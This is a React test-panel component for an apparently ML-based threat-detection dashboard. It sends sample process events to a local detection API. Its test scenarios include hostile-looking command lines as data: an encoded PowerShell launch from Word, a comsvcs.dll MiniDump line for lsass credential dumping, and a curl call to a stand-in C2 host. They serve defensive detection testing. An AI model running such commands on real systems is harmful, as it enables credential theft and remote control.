import React, { useState } from 'react';
import './TestPanel.css';

const TEST_SCENARIOS = {
  malicious_powershell: {
    name: '🔴 Malicious PowerShell',
    description: 'PowerShell spawned from Word with base64 encoding',
    event: {
      timestamp: new Date().toISOString(),
      event_type: 'process_creation',
      process_name: 'powershell.exe',
      parent_process: 'winword.exe',
      command_line: 'powershell.exe -enc aQBlAHgAIAAoAA==',
      user: 'alice',
      src_ip: '10.0.1.100',
      dst_ip: '192.168.1.50',
      dst_port: 4444,
      bytes_sent: 5000,
      bytes_recv: 2000
    }
  },
  credential_dumping: {
    name: '🔴 Credential Dumping',
    description: 'Suspicious lsass.exe memory dump attempt',
    event: {
      timestamp: new Date().toISOString(),
      event_type: 'process_creation',
      process_name: 'rundll32.exe',
      parent_process: 'cmd.exe',
      command_line: 'rundll32.exe C:\\windows\\system32\\comsvcs.dll MiniDump',
      user: 'admin',
      src_ip: '10.0.2.50',
      dst_ip: '10.0.2.100',
      dst_port: 445,
      bytes_sent: 15000,
      bytes_recv: 5000
    }
  },
  c2_beaconing: {
    name: '🔴 C2 Beaconing',
    description: 'Suspicious outbound connection to uncommon port',
    event: {
      timestamp: new Date().toISOString(),
      event_type: 'process_creation',
      process_name: 'cmd.exe',
      parent_process: 'explorer.exe',
      command_line: 'cmd.exe /c curl http://malicious-c2.com/beacon',
      user: 'bob',
      src_ip: '10.0.3.25',
      dst_ip: '185.220.101.50',
      dst_port: 8888,
      bytes_sent: 8000,
      bytes_recv: 3000
    }
  },
  benign_chrome: {
    name: '🟢 Benign Chrome',
    description: 'Normal Chrome browser launch',
    event: {
      timestamp: new Date().toISOString(),
      event_type: 'process_creation',
      process_name: 'chrome.exe',
      parent_process: 'explorer.exe',
      command_line: '--new-window https://google.com',
      user: 'bob',
      src_ip: '10.0.1.101',
      dst_ip: '8.8.8.8',
      dst_port: 443,
      bytes_sent: 1200,
      bytes_recv: 5000
    }
  },
  benign_update: {
    name: '🟢 Benign System Update',
    description: 'Legitimate Windows update process',
    event: {
      timestamp: new Date().toISOString(),
      event_type: 'process_creation',
      process_name: 'svchost.exe',
      parent_process: 'services.exe',
      command_line: '-k netsvcs -p',
      user: 'SYSTEM',
      src_ip: '10.0.1.50',
      dst_ip: '13.107.21.200',
      dst_port: 443,
      bytes_sent: 2500,
      bytes_recv: 15000
    }
  },
  custom: {
    name: '✏️ Custom Event',
    description: 'Create your own test event',
    event: {
      timestamp: new Date().toISOString(),
      event_type: 'process_creation',
      process_name: '',
      parent_process: '',
      command_line: '',
      user: '',
      src_ip: '',
      dst_ip: '',
      dst_port: 80,
      bytes_sent: 0,
      bytes_recv: 0
    }
  }
};

function TestPanel() {
  const [selectedScenario, setSelectedScenario] = useState('malicious_powershell');
  const [customEvent, setCustomEvent] = useState(TEST_SCENARIOS.custom.event);
  const [result, setResult] = useState(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState(null);

  const handleTest = async () => {
    setLoading(true);
    setError(null);
    setResult(null);

    try {
      const eventToTest = selectedScenario === 'custom'
        ? customEvent
        : TEST_SCENARIOS[selectedScenario].event;

      // Update timestamp to now
      eventToTest.timestamp = new Date().toISOString();

      const response = await fetch('http://localhost:8000/detect', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(eventToTest),
      });

      if (!response.ok) {
        throw new Error(`API error: ${response.status}`);
      }

      const data = await response.json();
      setResult({
        event: eventToTest,
        prediction: data
      });
    } catch (err) {
      setError(err.message);
    } finally {
      setLoading(false);
    }
  };

  const handleCustomChange = (field, value) => {
    setCustomEvent({
      ...customEvent,
      [field]: value
    });
  };

  const scenario = TEST_SCENARIOS[selectedScenario];

  return (
    <div className="card test-panel">
      <div className="card-header">
        <span>🧪 Test Detection</span>
      </div>

      <div className="test-section">
        <div className="section-title">Select Test Scenario</div>
        <div className="scenario-grid">
          {Object.keys(TEST_SCENARIOS).map(key => (
            <div
              key={key}
              className={`scenario-card ${selectedScenario === key ? 'selected' : ''}`}
              onClick={() => setSelectedScenario(key)}
            >
              <div className="scenario-name">{TEST_SCENARIOS[key].name}</div>
              <div className="scenario-desc">{TEST_SCENARIOS[key].description}</div>
            </div>
          ))}
        </div>
      </div>

      {selectedScenario === 'custom' && (
        <div className="test-section">
          <div className="section-title">Custom Event Details</div>
          <div className="custom-form">
            <div className="form-row">
              <label>Process Name:</label>
              <input
                type="text"
                value={customEvent.process_name}
                onChange={(e) => handleCustomChange('process_name', e.target.value)}
                placeholder="e.g., powershell.exe"
              />
            </div>
            <div className="form-row">
              <label>Parent Process:</label>
              <input
                type="text"
                value={customEvent.parent_process}
                onChange={(e) => handleCustomChange('parent_process', e.target.value)}
                placeholder="e.g., explorer.exe"
              />
            </div>
            <div className="form-row">
              <label>Command Line:</label>
              <input
                type="text"
                value={customEvent.command_line}
                onChange={(e) => handleCustomChange('command_line', e.target.value)}
                placeholder="e.g., cmd.exe /c whoami"
              />
            </div>
            <div className="form-row">
              <label>User:</label>
              <input
                type="text"
                value={customEvent.user}
                onChange={(e) => handleCustomChange('user', e.target.value)}
                placeholder="e.g., alice"
              />
            </div>
            <div className="form-row">
              <label>Source IP:</label>
              <input
                type="text"
                value={customEvent.src_ip}
                onChange={(e) => handleCustomChange('src_ip', e.target.value)}
                placeholder="e.g., 10.0.1.100"
              />
            </div>
            <div className="form-row">
              <label>Destination IP:</label>
              <input
                type="text"
                value={customEvent.dst_ip}
                onChange={(e) => handleCustomChange('dst_ip', e.target.value)}
                placeholder="e.g., 8.8.8.8"
              />
            </div>
            <div className="form-row">
              <label>Destination Port:</label>
              <input
                type="number"
                value={customEvent.dst_port}
                onChange={(e) => handleCustomChange('dst_port', parseInt(e.target.value))}
              />
            </div>
          </div>
        </div>
      )}

      <div className="test-section">
        <button
          className="test-button"
          onClick={handleTest}
          disabled={loading}
        >
          {loading ? '🔄 Analyzing...' : '🚀 Run Detection'}
        </button>
      </div>

      {error && (
        <div className="test-section">
          <div className="error-box">
            ❌ Error: {error}
            <div className="error-hint">
              Make sure the API is running at http://localhost:8000
            </div>
          </div>
        </div>
      )}

      {result && (
        <div className="test-section">
          <div className="section-title">🎯 Prediction Results</div>

          <div className="result-summary">
            <div className="result-main">
              <span className={`severity-badge severity-${result.prediction.severity}`}>
                {result.prediction.severity}
              </span>
              <div className="result-score">
                Threat Score: <strong>{(result.prediction.threat_score * 100).toFixed(1)}%</strong>
              </div>
            </div>

            <div className="result-details">
              <div className="result-row">
                <span className="result-label">Is Threat:</span>
                <span className={result.prediction.is_threat ? 'text-danger' : 'text-success'}>
                  {result.prediction.is_threat ? '⚠️ YES' : '✅ NO'}
                </span>
              </div>
              <div className="result-row">
                <span className="result-label">ML Probability:</span>
                <span>{(result.prediction.threat_probability * 100).toFixed(1)}%</span>
              </div>
              <div className="result-row">
                <span className="result-label">Anomaly Score:</span>
                <span>{(result.prediction.anomaly_score * 100).toFixed(1)}%</span>
              </div>
            </div>
          </div>

          <div className="result-explanation">
            <div className="explanation-title">💡 Explanation</div>
            <div className="explanation-text">{result.prediction.explanation}</div>
          </div>

          <div className="result-action">
            <div className="action-title">📋 Recommended Action</div>
            <div className="action-text">{result.prediction.recommended_action}</div>
          </div>

          <div className="result-features">
            <div className="features-title">🔍 Top Contributing Features</div>
            {result.prediction.top_features.map((feat, idx) => (
              <div key={idx} className="feature-row">
                <div className="feature-info">
                  <span className="feature-name">{feat.feature}</span>
                  <span className="feature-value">Value: {feat.value.toFixed(4)}</span>
                </div>
                <div className="feature-contribution">
                  <span className={`contribution-badge ${feat.contribution}`}>
                    {feat.contribution === 'increases' ? '↑' : '↓'}
                    {feat.contribution}
                  </span>
                  <span className="shap-value">SHAP: {feat.shap_value.toFixed(4)}</span>
                </div>
              </div>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}

export default TestPanel;
